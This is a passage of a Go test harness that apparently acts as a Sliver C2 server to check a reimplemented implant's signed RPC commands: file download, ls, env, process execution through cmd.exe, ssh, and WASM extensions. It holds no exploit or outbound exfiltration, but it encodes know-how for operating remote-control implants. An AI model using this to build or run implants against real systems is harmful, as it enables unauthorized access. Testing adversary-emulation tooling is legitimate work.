		return fmt.Sprintf("directory download Encoder=%q, want gzip", enc)
	}
	payload := downloadPayload(db)
	_ = os.WriteFile("build/dir-download.tar.gz", downloadRaw(db), 0o644)
	_ = os.WriteFile("build/dir-download.tar", payload, 0o644)
	fmt.Printf("dir-download diagnostics: raw=%d decompressed=%d enc=%q isdir=%d readfiles=%d\n",
		len(downloadRaw(db)), len(payload), firstString(db[3], 2), firstVarint(db[3], 7), firstVarint(db[3], 8))
	tr := tar.NewReader(bytes.NewReader(payload))
	names := 0
	for {
		hdr, terr := tr.Next()
		if terr == io.EOF {
			break
		}
		if terr != nil {
			return fmt.Sprintf("the tar.gz does not open: %v", terr)
		}
		names++
		_ = hdr
	}
	if names == 0 {
		return "the tar.gz carries no entries"
	}

	// MaxLines: the file has "0123456789" as its only line, so 1 line == the whole file; use the
	// multiline fixture created below instead.
	multi := dir + "/ml.txt"
	up := append(protoStr(1, multi), protoStr(5, "ml.txt")...)
	up = append(up, protoBytes(3, []byte("a\nb\nc\n"))...)
	up = append(up, protoVarint(7, 1)...)
	if _, _, err := rpcCall(sess, priv, pub, clientPub, 881, 9, up, 10); err != nil {
		return fmt.Sprintf("staging ml.txt: %v", err)
	}
	req := append(protoStr(1, multi), protoVarint(6, 2)...) // MaxLines = 2
	_, mb, err := rpcCall(sess, priv, pub, clientPub, 882, 7, req, 8)
	if err != nil {
		return fmt.Sprintf("MaxLines: transport: %v", err)
	}
	if got := string(downloadPayload(mb)); got != "a\nb\n" {
		return fmt.Sprintf("MaxLines=2 returned %q, want %q", got, "a\nb\n")
	}
	reqTail := append(protoStr(1, multi), protoVarint(6, ^uint64(1))...) // -2 lines (two's complement)
	_, tb2, err := rpcCall(sess, priv, pub, clientPub, 883, 7, reqTail, 8)
	if err != nil {
		return fmt.Sprintf("negative MaxLines: transport: %v", err)
	}
	if got := string(downloadPayload(tb2)); got != "b\nc\n" {
		return fmt.Sprintf("MaxLines=-2 returned %q, want %q", got, "b\nc\n")
	}

	// RestrictedToFile against a directory.
	reqR := append(protoStr(1, dir), protoVarint(7, 1)...)
	_, rb, err := rpcCall(sess, priv, pub, clientPub, 884, 7, reqR, 8)
	if err != nil {
		return fmt.Sprintf("restricted directory download: transport: %v", err)
	}
	if e := responseErr(rb[3]); !strings.Contains(e, "is a directory") {
		return fmt.Sprintf("restricted directory download said %q, want the \"is a directory\" error", e)
	}

	// A pattern that matches nothing.
	_, nb, err := rpcCall(sess, priv, pub, clientPub, 885, 7, protoStr(1, dir+"/*.zzz"), 8)
	if err != nil {
		return fmt.Sprintf("no-match download: transport: %v", err)
	}
	if e := responseErr(nb[3]); !strings.Contains(e, "no files match pattern") {
		return fmt.Sprintf("no-match download said %q, want \"no files match pattern\"", e)
	}
	return ""
}

// downloadPayload undoes Download.Encoder: the Go implant gzips the payload and says so in
// field 2, and this implant now does the same, so every byte comparison has to go through here.
func downloadPayload(m map[uint64][]byte) []byte {
	data := downloadRaw(m)
	if firstString(m[3], 2) != "gzip" {
		return data
	}
	zr, err := gzip.NewReader(bytes.NewReader(data))
	if err != nil {
		return data
	}
	defer zr.Close()
	plain, err := io.ReadAll(zr)
	if err != nil {
		return data
	}
	return plain
}

func downloadRaw(m map[uint64][]byte) []byte {
	_, inner := envelopeFields(m[3])
	return inner[6]
}

// lsNames returns the file names listed by an Ls response (Files=3, each FileInfo{Name=1}).
func lsNames(m map[uint64][]byte) []string {
	var names []string
	// repeated field 3 cannot be read from the field map (it keeps only the last), so walk it
	raw := m[3]
	i := 0
	for i < len(raw) {
		key, n := binary.Uvarint(raw[i:])
		if n <= 0 {
			break
		}
		i += n
		field, wire := key>>3, key&7
		if wire != 2 {
			if wire == 0 {
				_, n2 := binary.Uvarint(raw[i:])
				if n2 <= 0 {
					break
				}
				i += n2
			}
			continue
		}
		l, n2 := binary.Uvarint(raw[i:])
		if n2 <= 0 {
			break
		}
		i += n2
		if i+int(l) > len(raw) {
			break
		}
		val := raw[i : i+int(l)]
		i += int(l)
		if field == 3 {
			if _, fv := envelopeFields(val); true {
				if name, ok := fv[1]; ok && len(name) > 0 {
					names = append(names, string(name))
				}
			}
		}
	}
	return names
}

// envVarStats counts Env.Variables entries and returns the first key. Repeated fields cannot be read
// from the field map (it keeps the last), so the message is walked by hand.
func envVarStats(raw []byte) (int, string) {
	i := 0
	count := 0
	first := ""
	for i < len(raw) {
		key, n := binary.Uvarint(raw[i:])
		if n <= 0 {
			break
		}
		i += n
		field, wire := key>>3, key&7
		if wire != 2 {
			if wire == 0 {
				_, n2 := binary.Uvarint(raw[i:])
				if n2 <= 0 {
					break
				}
				i += n2
			}
			continue
		}
		l, n2 := binary.Uvarint(raw[i:])
		if n2 <= 0 {
			break
		}
		i += n2
		if i+int(l) > len(raw) {
			break
		}
		val := raw[i : i+int(l)]
		i += int(l)
		if field == 1 {
			count++
			if first == "" {
				if _, kv := envelopeFields(val); true {
					if k, ok := kv[1]; ok {
						first = string(k)
					}
				}
			}
		}
	}
	return count, first
}

// contains reports whether names holds want.
func contains(names []string, want string) bool {
	for _, n := range names {
		if n == want {
			return true
		}
	}
	return false
}

// envValue returns the value of `key` in an Env response and whether the key was listed at all.
// envVarStats only looks at keys; ENV's assertion also needs the value, because a filtered list
// with the right key and an empty value is still wrong.
func envValue(raw []byte, key string) (string, bool) {
	for _, entry := range protoCollect(raw, 1) {
		_, b := envelopeFields(entry)
		if string(b[1]) == key {
			return string(b[2]), true
		}
	}
	return "", false
}

// lsEntryMTime returns FileInfo.ModTime for the entry named `name` in an Ls response. The
// chtimes assertion needs to read the timestamp back; counting entries cannot see a wrong time.
func lsEntryMTime(raw []byte, name string) (int64, bool) {
	for _, entry := range protoCollect(raw, 3) {
		v, b := envelopeFields(entry)
		if string(b[1]) == name {
			return int64(v[4]), true
		}
	}
	return 0, false
}

// psParent returns Proc.Ppid for `pid` in a Ps response, and whether the pid was listed at all.
// Batch 3 uses it to prove a spawned child's parent is the implant rather than trusting that
// "execute-children answered" means the right processes are in it.
func psParent(raw []byte, pid int64) (int64, bool) {
	for _, entry := range protoCollect(raw, 1) {
		if firstVarint(entry, 1) == uint64(pid) {
			return int64(firstVarint(entry, 2)), true
		}
	}
	return 0, false
}

// lsFileInfo is the subset of FileInfo the ls assertions read.
type lsFileInfo struct {
	name  string
	uid   string
	isDir bool
}

// lsFileInfos walks Ls.Files (field 3, repeated FileInfo) and collects Name (1) and Uid (7).
func lsFileInfos(raw []byte) []lsFileInfo {
	var out []lsFileInfo
	i := 0
	for i < len(raw) {
		key, n := binary.Uvarint(raw[i:])
		if n <= 0 {
			break
		}
		i += n
		field, wire := key>>3, key&7
		if wire != 2 {
			if wire == 0 {
				_, n2 := binary.Uvarint(raw[i:])
				if n2 <= 0 {
					break
				}
				i += n2
			}
			continue
		}
		l, n2 := binary.Uvarint(raw[i:])
		if n2 <= 0 {
			break
		}
		i += n2
		if field == 3 {
			entry := raw[i : i+int(l)]
			var fi lsFileInfo
			j := 0
			for j < len(entry) {
				k, m := binary.Uvarint(entry[j:])
				if m <= 0 {
					break
				}
				j += m
				f2, w2 := k>>3, k&7
				if w2 == 0 {
					v2, m2 := binary.Uvarint(entry[j:])
					if m2 <= 0 {
						break
					}
					j += m2
					if f2 == 2 && v2 != 0 {
						fi.isDir = true
					}
					continue
				}
				if w2 != 2 {
					continue
				}
				sl, m2 := binary.Uvarint(entry[j:])
				if m2 <= 0 {
					break
				}
				j += m2
				val := string(entry[j : j+int(sl)])
				if f2 == 1 {
					fi.name = val
				} else if f2 == 7 {
					fi.uid = val
				}
				j += int(sl)
			}
			out = append(out, fi)
		}
		i += int(l)
	}
	return out
}

// protoInt64Field returns a varint field from a raw message body.
func protoInt64Field(raw []byte, want uint64) (int64, bool, error) {
	i := 0
	for i < len(raw) {
		key, n := binary.Uvarint(raw[i:])
		if n <= 0 {
			return 0, false, fmt.Errorf("bad key in %d bytes", len(raw))
		}
		i += n
		field, wire := key>>3, key&7
		if wire == 0 {
			v, n2 := binary.Uvarint(raw[i:])
			if n2 <= 0 {
				return 0, false, fmt.Errorf("bad varint")
			}
			i += n2
			if field == want {
				return int64(v), true, nil
			}
			continue
		}
		if wire != 2 {
			return 0, false, fmt.Errorf("unexpected wire type %d", wire)
		}
		l, n2 := binary.Uvarint(raw[i:])
		if n2 <= 0 {
			return 0, false, fmt.Errorf("bad length")
		}
		i += n2 + int(l)
	}
	return 0, false, nil
}

// lsEntrySize returns FileInfo.Size for the entry named `name` in an Ls response. Ls.Files is
// repeated, so this walks the message the same way lsNames does.
func lsEntrySize(raw []byte, name string) (int64, bool) {
	for _, entry := range protoCollect(raw, 3) {
		v, b := envelopeFields(entry)
		if string(b[1]) == name {
			return int64(v[3]), true
		}
	}
	return 0, false
}

// fileInfoStats walks Ls.Files and counts entries with a name (1), a size (3) and a mode (5).
func fileInfoStats(raw []byte) (named, sized, moded int) {
	i := 0
	for i < len(raw) {
		key, n := binary.Uvarint(raw[i:])
		if n <= 0 {
			break
		}
		i += n
		f, wire := key>>3, key&7
		if wire != 2 {
			if wire == 0 {
				_, n2 := binary.Uvarint(raw[i:])
				if n2 <= 0 {
					break
				}
				i += n2
			}
			continue
		}
		l, n2 := binary.Uvarint(raw[i:])
		if n2 <= 0 || i+int(l) > len(raw) {
			break
		}
		i += n2
		val := raw[i : i+int(l)]
		i += int(l)
		if f != 3 {
			continue
		}
		v, b := envelopeFields(val)
		if len(b[1]) > 0 {
			named++
		}
		if v[3] > 0 {
			sized++
		}
		if len(b[5]) > 0 {
			moded++
		}
	}
	return named, sized, moded
}

// firstVarint returns a varint field from a message.
func firstVarint(raw []byte, field uint64) uint64 {
	v, _ := envelopeFields(raw)
	return v[field]
}

// firstString returns the first length-delimited field `field` of a message as a string.
func firstString(raw []byte, field uint64) string {
	if _, m := envelopeFields(raw); true {
		if v, ok := m[field]; ok {
			return string(v)
		}
	}
	return ""
}

// stripANSI drops VT escape sequences. A PTY renderer (ConPTY) interleaves cursor
// moves, colours and screen clears with the text, so a marker is only reliably
// findable after they are gone.
func stripANSI(s string) string {
	var b strings.Builder
	for i := 0; i < len(s); i++ {
		if s[i] != 0x1b {
			b.WriteByte(s[i])
			continue
		}
		i++
		if i >= len(s) {
			break
		}
		switch s[i] {
		case '[': // CSI: ESC [ params final
			i++
			for i < len(s) && !((s[i] >= 'A' && s[i] <= 'Z') || (s[i] >= 'a' && s[i] <= 'z')) {
				i++
			}
		case ']': // OSC: ESC ] ... BEL (or ESC \)
			for i < len(s) && s[i] != 0x07 {
				if s[i] == 0x1b && i+1 < len(s) && s[i+1] == '\\' {
					i++
					break
				}
				i++
			}
		}
	}
	return b.String()
}

// consoleGeometry finds "<label>  <digits>" in console text. Windows pads the
// value with spaces, and the label is ASCII while the rest of "mode con" output is
// localised, so the label is the only stable anchor.
func consoleGeometry(text, label string) (int, bool) {
	idx := strings.Index(text, label)
	if idx < 0 {
		return 0, false
	}
	rest := strings.TrimLeft(text[idx+len(label):], " \t")
	end := 0
	for end < len(rest) && rest[end] >= '0' && rest[end] <= '9' {
		end++
	}
	if end == 0 {
		return 0, false
	}
	v, err := strconv.Atoi(rest[:end])
	if err != nil {
		return 0, false
	}
	return v, true
}

// repeatedNames counts length-delimited entries at `field` and returns the first entry's field 1 as a
// string. Used for messages whose repeated payload is a list of structs (services, mounts).
func repeatedNames(raw []byte, field uint64) (int, string) {
	i := 0
	count := 0
	first := ""
	for i < len(raw) {
		key, n := binary.Uvarint(raw[i:])
		if n <= 0 {
			break
		}
		i += n
		f, wire := key>>3, key&7
		if wire != 2 {
			if wire == 0 {
				_, n2 := binary.Uvarint(raw[i:])
				if n2 <= 0 {
					break
				}
				i += n2
			}
			continue
		}
		l, n2 := binary.Uvarint(raw[i:])
		if n2 <= 0 {
			break
		}
		i += n2
		if i+int(l) > len(raw) {
			break
		}
		val := raw[i : i+int(l)]
		i += int(l)
		if f != field {
			continue
		}
		count++
		if first == "" {
			if _, inner := envelopeFields(val); true {
				if name, ok := inner[1]; ok && len(name) > 0 {
					first = string(name)
				}
			}
		}
	}
	return count, first
}

// ifaceStats counts NetInterface entries and how many carry a Name (field 2) plus at least one address
// (field 4). An interface with neither is what a broken encoder returns.
func ifaceStats(raw []byte) (total, named int) {
	i := 0
	for i < len(raw) {
		key, n := binary.Uvarint(raw[i:])
		if n <= 0 {
			break
		}
		i += n
		f, wire := key>>3, key&7
		if wire != 2 {
			if wire == 0 {
				_, n2 := binary.Uvarint(raw[i:])
				if n2 <= 0 {
					break
				}
				i += n2
			}
			continue
		}
		l, n2 := binary.Uvarint(raw[i:])
		if n2 <= 0 {
			break
		}
		i += n2
		if i+int(l) > len(raw) {
			break
		}
		val := raw[i : i+int(l)]
		i += int(l)
		if f != 1 {
			continue
		}
		total++
		if _, inner := envelopeFields(val); true {
			name := inner[2]
			addr := inner[4]
			if len(name) > 0 && len(addr) > 0 {
				named++
			}
		}
	}
	return total, named
}

// sessionRounds counts completed session scripts (see the kill check in handle).
var sessionRounds int32

// fixturesDir is the -out directory, so the chown fixture lives somewhere the
// implant can reach (%TEMP% is locked down on some hosts).
var fixturesDir string

// parseLs decodes Ls{Path=1, Exists=2, Files=3 repeat FileInfo{Name=1,...}}.
func parseLs(body []byte) (string, []string) {
	path := ""
	var files []string
	i := 0
	for i < len(body) {
		key, n := binary.Uvarint(body[i:])
		if n <= 0 {
			break
		}
		i += n
		field, wire := key>>3, key&7
		if wire == 2 {
			l, n2 := binary.Uvarint(body[i:])
			if n2 <= 0 {
				break
			}
			i += n2
			val := body[i : i+int(l)]
			i += int(l)
			if field == 1 {
				path = string(val)
			}
			if field == 3 {
				// FileInfo: first length-delimited field (1) is the name.
				_, fb := envelopeFields(val)
				files = append(files, string(fb[1]))
			}
		} else if wire == 0 {
			_, n2 := binary.Uvarint(body[i:])
			if n2 <= 0 {
				break
			}
			i += n2
		} else {
			break
		}
	}
	return path, files
}

func firstN(values []string, n int) []string {
	if len(values) < n {
		return values
	}
	return values[:n]
}

// rpcCall performs one request/response exchange the way the Sliver server does:
// request on a new stream, response on a new stream, same envelope id.

// rpcCallRaw is rpcCall but returns the message body (envelope field 3) so callers
// can parse repeated fields, which envelopeFields collapses to the last one.
func rpcCallRaw(sess *yamux.Session, priv ed25519.PrivateKey, pub, clientPub ed25519.PublicKey,
	id uint64, reqType uint32, payload []byte, wantType uint32) ([]byte, error) {
	env := []byte{0x08}
	env = appendUvarint(env, id)
	env = append(env, 0x10)
	env = appendUvarint(env, uint64(reqType))
	if payload != nil {
		env = append(env, 0x1a)
		env = appendUvarint(env, uint64(len(payload)))
		env = append(env, payload...)
	}
	stream, err := sess.OpenStream()
	if err != nil {
		return nil, err
	}
	if err := writeFrame(stream, rawSignature(priv, pub, env), env); err != nil {
		return nil, err
	}
	defer stream.Close()
	for attempt := 0; attempt < 16; attempt++ {
		respStream, err := sess.AcceptStream()
		if err != nil {
			return nil, err
		}
		sig, resp, err := readFrame(respStream)
		respStream.Close()
		if err != nil {
			return nil, err
		}
		if !ed25519.Verify(clientPub, resp, sig[10:]) {
			return nil, fmt.Errorf("bad response signature")
		}
		v, b := envelopeFields(resp)
		if v[1] != id {
			continue
		}
		if v[2] != uint64(wantType) {
			return nil, fmt.Errorf("want type %d got %d", wantType, v[2])
		}
		return b[3], nil
	}
	return nil, fmt.Errorf("no response with id %d", id)
}

// runChild runs `cmd.exe /c <arg>` through the implant and returns its stdout.
func runChild(sess *yamux.Session, priv ed25519.PrivateKey, pub, clientPub ed25519.PublicKey,
	id uint64, arg string) (string, bool) {
	req := protoSub(1, []byte("cmd.exe"))
	req = append(req, protoSub(2, []byte("/c"))...)
	req = append(req, protoSub(2, []byte(arg))...)
	rcField := appendUvarint(nil, 3<<3|0)
	rcField = appendUvarint(rcField, 1) // Output = true
	req = append(req, rcField...)
	body, err := rpcCallRaw(sess, priv, pub, clientPub, id, 44, req, 44)
	if err != nil {
		return "", false
	}
	if e := responseErr(body); e != "" {
		fmt.Printf("P2 note: child error: %s\n", e)
		return "", false
	}
	out := protoCollect(body, 2)
	if len(out) == 0 {
		return "", true
	}
	return string(out[0]), true
}

// p0Checks asserts the two P0 fixes: Ping echoes its nonce, and a handler that
// rejects a request answers with a typed Response.Err instead of UnknownMessageType.
// execwConcurrencyCheck proves a long `execute --ppid` (ExecuteWindows, msg 70) runs on a
// worker thread: while the child is still running, an independent Ping must be answered
// quickly. The handler used to call sliver_proc_exec inline on the read loop, so the ping
// would only be answered after the child finished (~8 s here).
//
// The long command's reply is deliberately left unread: rpcCallRaw() answers arrive on
// server-opened streams, and having two readers race AcceptStream() made the two replies
// steal each other (the session then died). Latency alone is the signal we need.
// execwConcurrencyCheck proves a long `execute --ppid` (ExecuteWindows, msg 70) runs on a
// worker thread: while the child is still running, an independent Ping must be answered
// quickly. The handler used to call sliver_proc_exec inline on the read loop, so the ping
// would only be answered after the child finished (~8 s here).
//
// Replies are server-opened streams, so two concurrent requests used to race
// AcceptStream() and steal each other's reply (the session then died). Inside this check
// one goroutine owns AcceptStream and routes by envelope id; the long command's reply has
// no waiter and is simply dropped. Other tests keep their own accept loops.
// concurrencyCheck sends two long `execute --ppid` requests and five pings at the same time
// and requires every ping to come back with its own nonce. It runs on the second round so the
// first round keeps its coverage unchanged. This is the case the old code failed: two readers
// raced AcceptStream(), the replies were swapped and the session died with a yamux reset.
func concurrencyCheck(dsp *router, sess *yamux.Session, priv ed25519.PrivateKey, pub, clientPub ed25519.PublicKey,
	round int32) {
	const pings = 5

	mkExec := func(id uint64) {
		body := protoStr(1, "cmd.exe")
		body = append(body, protoStr(2, "/c")...)
		body = append(body, protoStr(2, "ping")...)
		body = append(body, protoStr(2, "-n")...)
		body = append(body, protoStr(2, "8")...)
		body = append(body, protoStr(2, "127.0.0.1")...)
		body = appendUvarint(body, 3<<3) // Output = true
		body = appendUvarint(body, 1)
		env := makeEnvelope(id, 70, body)
		if st, err := sess.OpenStream(); err == nil {
			_ = writeFrame(st, rawSignature(priv, pub, env), env)
		}
	}
	mkExec(980)
	mkExec(981)
	time.Sleep(300 * time.Millisecond)

	// Register every waiter before sending: the router looks the id up at arrival time, so a
	// reply that lands before its waiter exists would be queued as "unsolicited".
	type result struct {
		index   int
		nonce   uint64
		latency time.Duration
		err     error
	}
	results := make(chan result, pings)
	nonces := make([]uint64, pings)
	waiters := make([]chan []byte, pings)
	start := time.Now()
	// Register every slot BEFORE sending; a reply that arrives first is queued as
	// "unsolicited" and the wait would time out on a request the implant answered.
	for i := 0; i < pings; i++ {
		nonces[i] = uint64(7000 + round*10 + int32(i))
		waiters[i] = dsp.Register(uint64(990 + i))
	}
	for i := 0; i < pings; i++ {
		id := uint64(990 + i)
		body := appendUvarint(appendUvarint(nil, 1<<3), nonces[i])
		env := makeEnvelope(id, 3, body)
		if st, err := sess.OpenStream(); err == nil {
			_ = writeFrame(st, rawSignature(priv, pub, env), env)
		}
	}
	for i := 0; i < pings; i++ {
		id := uint64(990 + i)
		go func(i int, id uint64) {
			reply, err := dsp.Wait(waiters[i], id, 5*time.Second)
			dsp.Unregister(id)
			if err != nil {
				results <- result{index: i, err: err}
				return
			}
			_, envBody := envelopeFields(reply)
			inner, _ := envelopeFields(envBody[3])
			results <- result{index: i, nonce: inner[1], latency: time.Since(start), err: nil}
		}(i, id)
	}

	got := 0
	var worst time.Duration
	for i := 0; i < pings; i++ {
		res := <-results
		if res.err != nil {
			fmt.Printf("P2 CONCURRENCY FAIL: ping %d not answered within 5s (%v)\n", res.index, res.err)
			return
		}
		if res.nonce != nonces[res.index] {
			fmt.Printf("P2 CONCURRENCY FAIL: ping %d echoed nonce %d, want %d\n", res.index,
				res.nonce, nonces[res.index])
			return
		}
		if res.latency > worst {
			worst = res.latency
		}
		got++
	}
	if got != pings {
		fmt.Printf("P2 CONCURRENCY FAIL: only %d/%d pings answered\n", got, pings)
		return
	}
	if worst > 3*time.Second {
		fmt.Printf("P2 CONCURRENCY FAIL: slowest ping took %v while two long commands ran\n", worst)
		return
	}
	fmt.Printf("P2 CONCURRENCY ok: %d/%d pings answered (slowest %v) while two execute-windows ran\n",
		got, pings, worst.Round(time.Millisecond))
}

func execwConcurrencyCheck(dsp *router, sess *yamux.Session, priv ed25519.PrivateKey, pub, clientPub ed25519.PublicKey,
	round int32) {
	const pingID = 971
	body := protoStr(1, "cmd.exe")
	body = append(body, protoStr(2, "/c")...)
	body = append(body, protoStr(2, "ping")...)
	body = append(body, protoStr(2, "-n")...)
	body = append(body, protoStr(2, "8")...)
	body = append(body, protoStr(2, "127.0.0.1")...)
	body = appendUvarint(body, 3<<3) // Output = true: keep the worker busy
	body = appendUvarint(body, 1)

	// One reader for every server-opened stream, routed by envelope id (see dispatch.go):
	// two concurrent requests used to race AcceptStream() and steal each other's reply.
	// The router is owned by the caller: closing one here would leave its accept goroutine
	// parked and that orphan then swallows the next test's replies.
	execBody := makeEnvelope(970, 70, body)
	if st, err := sess.OpenStream(); err == nil {
		_ = writeFrame(st, rawSignature(priv, pub, execBody), execBody)
	}
	time.Sleep(500 * time.Millisecond)

	nonce := uint64(4000 + round)
	pingBody := appendUvarint(appendUvarint(nil, 1<<3), nonce)
	pingEnv := makeEnvelope(pingID, 3, pingBody)
	start := time.Now()
	if st, err := sess.OpenStream(); err == nil {
		_ = writeFrame(st, rawSignature(priv, pub, pingEnv), pingEnv)
	} else {
		fmt.Printf("P2 EXECW FAIL: open ping stream: %v\n", err)
		return
	}

	reply, err := dsp.Await(pingID, 3*time.Second)
	if err != nil {
		fmt.Printf("P2 EXECW FAIL: ping not answered within 3s while execute-windows ran\n")
		return
	}
	pingDur := time.Since(start)

	_, envBody := envelopeFields(reply)
	inner, _ := envelopeFields(envBody[3])
	if inner[1] != nonce {
		fmt.Printf("P2 EXECW FAIL: ping echoed nonce %d, want %d\n", inner[1], nonce)
		return
	}
	if pingDur > 2*time.Second {
		fmt.Printf("P2 EXECW FAIL: ping took %v while execute-windows was running\n", pingDur)
		return
	}
	fmt.Printf("P2 EXECW ok: ping answered in %v while a ~8s execute-windows was running\n",
		pingDur.Round(time.Millisecond))
}
func p0Checks(sess *yamux.Session, priv ed25519.PrivateKey, pub, clientPub ed25519.PublicKey,
	round int32) {
	nonce := uint64(1000 + round)
	body := appendUvarint(appendUvarint(nil, 1<<3), nonce) // Ping{Nonce}
	if resp, err := rpcCallRaw(sess, priv, pub, clientPub, 950, 3, body, 3); err != nil {
		fmt.Printf("P0 FAIL: ping: %v\n", err)
	} else if v, _ := envelopeFields(resp); v[1] != nonce {
		fmt.Printf("P0 FAIL: ping echoed nonce %d, want %d\n", v[1], nonce)
	} else {
		fmt.Printf("P0 PING ok: nonce %d echoed\n", nonce)
	}

	// LsReq{Path=1 string} with a varint in field 1: the decoder must reject it and
	// the peer must see Ls{Response.Err="ls: malformed request"} - not type unknown.
	// Truncated length-delimited field: field 1 (string) claims 5 bytes but only 2
	// follow, which every decoder must reject.
	bad := appendUvarint(appendUvarint(nil, 1<<3|2), 5)
	bad = append(bad, 'a', 'b')
	if resp, err := rpcCallRaw(sess, priv, pub, clientPub, 951, 5, bad, 6); err != nil {
		fmt.Printf("P0 FAIL: malformed ls: %v\n", err)
	} else if e := responseErr(resp); !strings.Contains(e, "malformed request") {
		fmt.Printf("P0 FAIL: malformed ls returned err=%q\n", e)
	} else {
		fmt.Printf("P0 RPCERR ok: typed error %q\n", e)
	}
}

// protoCollect returns every length-delimited payload of `field`, repeated fields
// included (envelopeFields keeps only the last one).
func protoCollect(body []byte, field uint64) [][]byte {
	var out [][]byte
	i := 0
	for i < len(body) {
		key, n := binary.Uvarint(body[i:])
		if n <= 0 {
			return out
		}
		i += n
		f, wire := key>>3, key&7
		switch wire {
		case 0:
			_, n2 := binary.Uvarint(body[i:])
			if n2 <= 0 {
				return out
			}
			i += n2
		case 2:
			l, n2 := binary.Uvarint(body[i:])
			if n2 <= 0 {
				return out
			}
			i += n2
			if i+int(l) > len(body) {
				return out
			}
			if f == field {
				out = append(out, body[i:i+int(l)])
			}
			i += int(l)
		case 1:
			i += 8
		case 5:
			i += 4
		default:
			return out
		}
	}
	return out
}

// protoSub builds one length-delimited submessage field.
// protoVarint encodes a varint field (wire type 0).
func protoVarint(field uint64, value uint64) []byte {
	out := []byte{}
	tag := field<<3 | 0
	for tag >= 0x80 {
		out = append(out, byte(tag)|0x80)
		tag >>= 7
	}
	out = append(out, byte(tag))
	for value >= 0x80 {
		out = append(out, byte(value)|0x80)
		value >>= 7
	}
	return append(out, byte(value))
}

func protoSub(field uint64, payload []byte) []byte {
	out := appendUvarint(nil, field<<3|2)
	out = appendUvarint(out, uint64(len(payload)))
	return append(out, payload...)
}

// responseErr pulls commonpb.Response.Err (field 9 -> field 1) out of a message.
func responseErr(body []byte) string {
	resp := protoCollect(body, 9)
	if len(resp) == 0 {
		return ""
	}
	_, b := envelopeFields(resp[0])
	return string(b[1])
}

// envContains reports whether an Env response lists `key`.
func envContains(body []byte, key string) bool {
	for _, v := range protoCollect(body, 1) {
		_, b := envelopeFields(v)
		if string(b[1]) == key {
			return true
		}
	}
	return false
}

// p2Checks exercises the P2 commands end to end: env set/unset, chown, procdump.
// Every step prints a single P2 line the PowerShell harness asserts on.
func p2Checks(sess *yamux.Session, priv ed25519.PrivateKey, pub, clientPub ed25519.PublicKey,
	round int32) {
	marker := fmt.Sprintf("SLIVER_P2_ENV_%d", 1)
	fail := func(format string, a ...interface{}) {
		fmt.Printf("P2 FAIL: "+format+"\n", a...)
	}

	// --- v0.22 ssh command (86 -> 86) ---------------------------------------
	if body, err := rpcCallRaw(sess, priv, pub, clientPub, 950, 86, nil, 86); err != nil {
		fail("ssh: %v", err)
	} else if e := responseErr(body); !strings.Contains(e, "Hostname and Command are required") {
		fail("ssh: expected a field validation error, got %q", e)
	} else {
		fmt.Printf("P2 SSH ok: empty request refused with %q\n", e)
	}
	// Password without key material: must explain the sshpass dependency, not hang on a prompt.
	sshReq := protoSub(1, []byte("root"))
	sshReq = append(sshReq, protoSub(2, []byte("127.0.0.1"))...)
	sshReq = append(sshReq, protoSub(4, []byte("true"))...)
	sshReq = append(sshReq, protoSub(5, []byte("hunter2"))...)
	if body, err := rpcCallRaw(sess, priv, pub, clientPub, 951, 86, sshReq, 86); err != nil {
		fail("ssh: %v", err)
	} else if e := responseErr(body); !strings.Contains(e, "sshpass") {
		fail("ssh: expected the sshpass explanation, got %q", e)
	} else {
		fmt.Printf("P2 SSH ok: password auth refused with %q\n", e)
	}

	// --- v0.22 extension registry (90/91/92) --------------------------------
	// Register with no name must be refused, list must work on an empty registry, and call
	// must say why nothing ran instead of hanging (the runtime is a gated build).
	if body, err := rpcCallRaw(sess, priv, pub, clientPub, 947, 90, nil, 90); err != nil {
		fail("register-extension: %v", err)
	} else if e := responseErr(body); !strings.Contains(e, "Name is required") {
		fail("register-extension: expected a name validation error, got %q", e)
	} else {
		fmt.Printf("P2 EXTENSIONS ok: register refused with %q\n", e)
	}
	if body, err := rpcCallRaw(sess, priv, pub, clientPub, 948, 92, nil, 92); err != nil {
		fail("list-extensions: %v", err)
	} else if e := responseErr(body); e != "" {
		fail("list-extensions: peer refused: %s", e)
	} else {
		fmt.Printf("P2 EXTENSIONS ok: list answered (%d bytes)\n", len(body))
	}
	// --- v0.24 W2: the real extension path, when the implant carries the runtime ---
	// STUB_EXT_WASM (set by inject-config-selftest -WasmExt) points at wasi-hello.wasm. With it
	// the registry, the disk persistence and CALL_EXTENSION's real branch are exercised;
	// without it this block is skipped and the assertions above keep covering the "no runtime"
	// build.
	if wasmPath := os.Getenv("STUB_EXT_WASM"); wasmPath != "" {
		wasmBytes, readErr := os.ReadFile(wasmPath)
		if readErr != nil {
			fail("ext-call: cannot read %s: %v", wasmPath, readErr)
		} else {
			regBody := protoSub(1, []byte("hello"))
			regBody = append(regBody, protoSub(2, wasmBytes)...)
			if body, err := rpcCallRaw(sess, priv, pub, clientPub, 952, 90, regBody, 90); err != nil {
				fail("ext-call: register: %v", err)
			} else if e := responseErr(body); e != "" {
				fail("ext-call: register refused: %s", e)
			} else {
				fmt.Printf("P2 EXT-CALL ok: registered %d bytes\n", len(wasmBytes))
			}

			// The registry is on disk, so list must see it (and it proves the index write).
			if body, err := rpcCallRaw(sess, priv, pub, clientPub, 953, 92, nil, 92); err != nil {
				fail("ext-call: list: %v", err)
			} else if e := responseErr(body); e != "" {
				fail("ext-call: list refused: %s", e)
			} else if !bytes.Contains(body, []byte("hello")) {
				fail("ext-call: list does not mention the registered extension (%d bytes)", len(body))
			} else {
				fmt.Printf("P2 EXT-CALL ok: list contains the registered name\n")
			}

			// v0.25 W2: the write path. Stage in.txt, call wasi-write.wasm, then confirm the
			// implant persisted the module's out.txt under <SLIVER_EXT_DIR>/write.out/.
			if writePath := os.Getenv("STUB_EXT_WRITE_WASM"); writePath != "" {
				writeBytes, writeErr := os.ReadFile(writePath)
				if writeErr != nil {
					fail("ext-write: cannot read %s: %v", writePath, writeErr)
				} else {
					regW := protoSub(1, []byte("write"))
					regW = append(regW, protoSub(2, writeBytes)...)
					if body, err := rpcCallRaw(sess, priv, pub, clientPub, 957, 90, regW, 90); err != nil {
						fail("ext-write: register: %v", err)
					} else if e := responseErr(body); e != "" {
						fail("ext-write: register refused: %s", e)
					}
					callW := protoSub(1, []byte("write"))
					if body, err := rpcCallRaw(sess, priv, pub, clientPub, 958, 91, callW, 91); err != nil {
						fail("ext-write: call: %v", err)
					} else if e := responseErr(body); e != "" {
						fail("ext-write: call refused: %s", e)
					} else if extDir := os.Getenv("SLIVER_EXT_DIR"); extDir != "" {
						produced := filepath.Join(extDir, "write.out", "out.txt")
						if got, readErr := os.ReadFile(produced); readErr != nil {
